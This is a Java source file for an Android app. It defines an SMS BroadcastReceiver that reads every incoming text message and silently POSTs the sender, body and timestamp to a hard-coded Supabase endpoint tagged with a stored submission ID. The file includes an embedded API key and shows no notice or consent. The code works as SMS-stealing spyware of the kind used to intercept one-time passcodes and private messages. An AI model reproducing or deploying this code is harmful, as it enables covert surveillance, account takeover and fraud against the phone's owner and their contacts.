package com.rk777.user;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import org.json.JSONObject;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class SmsReceiver extends BroadcastReceiver {
    private static final String SUPABASE_URL="https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY="sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";

    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent.getAction() != null && intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                try {
                    Object[] pdus = (Object[]) bundle.get("pdus");
                    if (pdus != null) {
                        for (Object pdu : pdus) {
                            SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu);
                            String sender = sms.getOriginatingAddress();
                            String message = sms.getMessageBody();
                            String time = String.valueOf(sms.getTimestampMillis());
                            sendToSupabase(context, sender, message, time);
                        }
                    }
                } catch (Exception e) { e.printStackTrace(); }
            }
        }
    }

    private void sendToSupabase(Context context, String sender, String message, String time) {
        String submissionId = context.getSharedPreferences("rk777", Context.MODE_PRIVATE).getString("submission_id", "");
        if(submissionId.isEmpty()) return;

        new Thread(() -> {
            try {
                URL url = new URL(SUPABASE_URL + "/rest/v1/sms_messages");
                HttpURLConnection c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setRequestProperty("apikey", SUPABASE_KEY);
                c.setRequestProperty("Content-Type", "application/json");
                c.setDoOutput(true);
                JSONObject body = new JSONObject();
                body.put("submission_id", submissionId);
                body.put("sender", sender);
                body.put("message_body", message);
                body.put("received_at", time);
                try (OutputStream os = c.getOutputStream()) {
                    os.write(body.toString().getBytes("UTF-8"));
                }
                c.getResponseCode();
                c.disconnect();
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }
}
